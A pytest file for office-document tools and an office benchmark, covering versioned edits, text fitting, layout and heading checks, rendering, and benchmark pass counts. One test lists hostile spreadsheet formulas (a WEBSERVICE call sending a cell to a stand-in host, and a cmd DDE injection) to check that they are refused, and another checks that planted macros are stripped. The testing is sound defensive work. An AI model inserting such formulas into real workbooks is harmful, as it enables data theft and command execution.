"""Office tools, perception, verification and the office benchmark. Tests needing LibreOffice skip without it."""
import ast
import importlib.util
import shutil
import subprocess
import sys
import zipfile
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

import docx
import office_bench as bench
import openpyxl
from office import soffice, textfit, tools, verify
from office.files import file_hash, load, next_version
from office.perceive import describe, render
from pptx import Presentation
from pptx.util import Cm, Pt

FILES = ROOT / "office_bench" / "files"
needs_soffice = pytest.mark.skipif(not soffice.available(), reason="LibreOffice is not installed")


def copy(tmp_path, name):
    return Path(shutil.copy(FILES / name, tmp_path / name))


def test_next_version_never_reuses_a_name(tmp_path):
    path = tmp_path / "a.docx"
    assert next_version(path).name == "a.v2.docx"
    (tmp_path / "a.v4.docx").touch()
    assert next_version(path).name == next_version(tmp_path / "a.v2.docx").name == "a.v5.docx"
    assert next_version(tmp_path / "b.xlsm").name == "b.v2.xlsx"


def test_tools_write_versions_and_keep_the_original(tmp_path):
    path = copy(tmp_path, "d02_supplier.docx")
    digest = file_hash(path)
    first = tools.replace_text(path, "Rahim Traders", "Rahim & Sons")
    second = tools.set_cell(Path(first["path"]), 0, 3, 0, "New Weaver")
    assert first["count"] == 3 and Path(second["path"]).name == "d02_supplier.v3.docx"
    assert file_hash(path) == digest and verify.original_unchanged(path, digest) == []
    assert verify.original_unchanged(path, "0") != []
    assert load(second["path"]).tables[0].cell(3, 0).text == "New Weaver"


def test_replace_across_runs_keeps_formatting():
    doc = docx.Document()
    paragraph = doc.add_paragraph("Pay Rah")
    paragraph.add_run("im Trad").bold = True
    paragraph.add_run("ers today")
    assert tools.replace_text(doc, "Rahim Traders", "Mitu")["count"] == 1
    assert paragraph.text == "Pay Mitu today"


def test_unsafe_formulas_are_refused_and_values_stay_text():
    book = openpyxl.Workbook()
    for formula in ('=WEBSERVICE("http://x.test/"&A1)', "=cmd|'/c calc'!A0", '=HYPERLINK("http://x.test","a")'):
        with pytest.raises(ValueError):
            tools.set_formula(book, "Sheet", "A1", formula)
    tools.set_value(book, "Sheet", "B1", "=1+1")
    assert book["Sheet"]["B1"].data_type == "s"


def test_pptx_tools(tmp_path):
    path = copy(tmp_path, "p01_pitch.pptx")
    assert textfit.overflows(load(path).slides[1].shapes[1])
    done = tools.fit_text(path, 2, "Story")
    assert done["fits"] and 10 <= done["size"] < 24
    assert verify.slide_problems(done["path"], ("overflow",)) == []
    prs = load(path)
    tools.add_slide(prs, "Title and Content", "New", ["one", "two"])
    moved = tools.move_shape(prs, 3, "title", left=2)
    assert moved["cm"]["left"] == 2 and moved["cm"]["width"] > 0
    with pytest.raises(ValueError):
        tools.add_slide(prs, "No such layout")


def _with_macros(path, target, old_type, new_type):
    with zipfile.ZipFile(path) as src, zipfile.ZipFile(target, "w") as dst:
        for name in src.namelist():
            data = src.read(name)
            if name == "[Content_Types].xml":
                text = data.decode().replace(old_type, new_type)
                data = text.replace("</Types>", '<Override PartName="/x/vbaProject.bin" '
                                    'ContentType="application/vnd.ms-office.vbaProject"/></Types>').encode()
            dst.writestr(name, data)
        dst.writestr("x/vbaProject.bin", b"macro")
    return target


@pytest.mark.parametrize("seed, suffix, main, macro", [
    ("d03_plan.docx", ".docm", "openxmlformats-officedocument.wordprocessingml.document.main+xml",
     "ms-word.document.macroEnabled.main+xml"),
    ("x04_expense.xlsx", ".xlsm", "openxmlformats-officedocument.spreadsheetml.sheet.main+xml",
     "ms-excel.sheet.macroEnabled.main+xml"),
    ("p04_close.pptx", ".pptm", "openxmlformats-officedocument.presentationml.presentation.main+xml",
     "ms-powerpoint.presentation.macroEnabled.main+xml"),
])
def test_macros_are_dropped(tmp_path, seed, suffix, main, macro):
    source = _with_macros(FILES / seed, tmp_path / f"m{suffix}", f"application/vnd.{main}", f"application/vnd.{macro}")
    out = tools.save(load(source), source)
    assert out.suffix == suffix[:-1] + "x"
    with zipfile.ZipFile(out) as package:
        assert not any("vba" in name.lower() for name in package.namelist())
        assert "macroEnabled" not in package.read("[Content_Types].xml").decode()


def test_layout_checks(tmp_path):
    assert any("overlaps" in p for p in verify.slide_problems(FILES / "p06_overlap.pptx"))
    assert any("outside" in p for p in verify.slide_problems(FILES / "p05_outside.pptx"))
    prs = Presentation()
    slide = prs.slides.add_slide(prs.slide_layouts[6])
    slide.shapes.add_shape(1, Cm(1), Cm(1), Cm(10), Cm(5))  # a backdrop behind a text box is fine
    box = slide.shapes.add_textbox(Cm(2), Cm(2), Cm(6), Cm(2))
    box.text_frame.text = "Hello"
    box.text_frame.paragraphs[0].font.size = Pt(14)
    prs.save(tmp_path / "back.pptx")
    assert verify.slide_problems(tmp_path / "back.pptx") == []


def test_heading_and_presence_checks(tmp_path):
    assert len(verify.heading_problems(FILES / "d01_report.docx")) == 3
    doc = docx.Document()
    doc.add_heading("One", 1)
    doc.add_heading("Three", 3)
    doc.save(tmp_path / "jump.docx")
    assert "jumps" in verify.heading_problems(tmp_path / "jump.docx")[0]
    assert verify.sections_exist(tmp_path / "jump.docx", ["One"]) == []
    assert verify.sections_exist(tmp_path / "jump.docx", ["Two"])
    assert verify.slides_exist(FILES / "p04_close.pptx", 3)
    assert verify.sheets_exist(FILES / "x01_sales.xlsx", ["Summary"])
    assert verify.chart_exists(FILES / "x05_monthly.xlsx", "Monthly")


def test_perceive_names_problems_and_is_capped():
    slides = describe(FILES / "p01_pitch.pptx")
    assert "text overflows 'Story'" in slides and "OVERFLOW" in slides and "cm" in slides
    assert "looks like a heading" in describe(FILES / "d01_report.docx")
    short = describe(FILES / "p01_pitch.pptx", max_chars=200)
    assert len(short) <= 200 and short.endswith("(cut: file view is capped)")


@needs_soffice
def test_errors_are_found_after_recalculation():
    assert any("#REF!" in e for e in verify.error_cells(FILES / "x02_commission.xlsx"))
    assert any("#DIV/0!" in e for e in verify.error_cells(FILES / "x09_margin.xlsx"))
    assert verify.totals_match(FILES / "x01_sales.xlsx", "Sales", "D2:D7", "D8")
    view = describe(FILES / "x02_commission.xlsx")
    assert "error Sales!E2: #REF!" in view and "-> 54000" in view


@needs_soffice
@pytest.mark.parametrize("name", ["d06_notice.docx", "x01_sales.xlsx", "p01_pitch.pptx"])
def test_render_makes_page_images(tmp_path, name):
    pages = render(FILES / name, tmp_path / "pages")
    assert pages and pages[0].read_bytes().startswith(b"\x89PNG")


@needs_soffice
def test_reference_passes_all_and_nothing_fails_all():
    tasks = bench.load_tasks()
    assert len(tasks) == 38 and all((ROOT / "office_bench" / t["file"]).exists() for t in tasks)
    assert {c["type"] for t in tasks for c in t["checks"]} <= set(bench.checks.CHECKS)
    good = bench.run("reference")
    assert good["totals"]["all"]["tasks_passed"] == 38, bench.report(good)
    idle = bench.run("nothing")
    assert idle["totals"]["all"]["tasks_passed"] == 0


def test_seed_files_are_reproducible(tmp_path):
    subprocess.run([sys.executable, str(ROOT / "office_bench" / "make_files.py"), "--out", str(tmp_path)], check=True,
                   capture_output=True)
    assert {p.name: file_hash(p) for p in tmp_path.iterdir()} == {p.name: file_hash(p) for p in FILES.iterdir()}


def test_office_modules_are_short_and_browser_free():
    assert importlib.util.find_spec("office")
    for path in [*(ROOT / "office").glob("*.py"), *(ROOT / "office_bench").glob("*.py"), ROOT / "office_bench.py"]:
        source = path.read_text(encoding="utf-8")
        assert len(source.splitlines()) <= 150, path.name
        for node in ast.walk(ast.parse(source)):
            names = [a.name for a in node.names] if isinstance(node, (ast.Import, ast.ImportFrom)) else []
            assert "playwright" not in " ".join([getattr(node, "module", "") or "", *names]), path.name
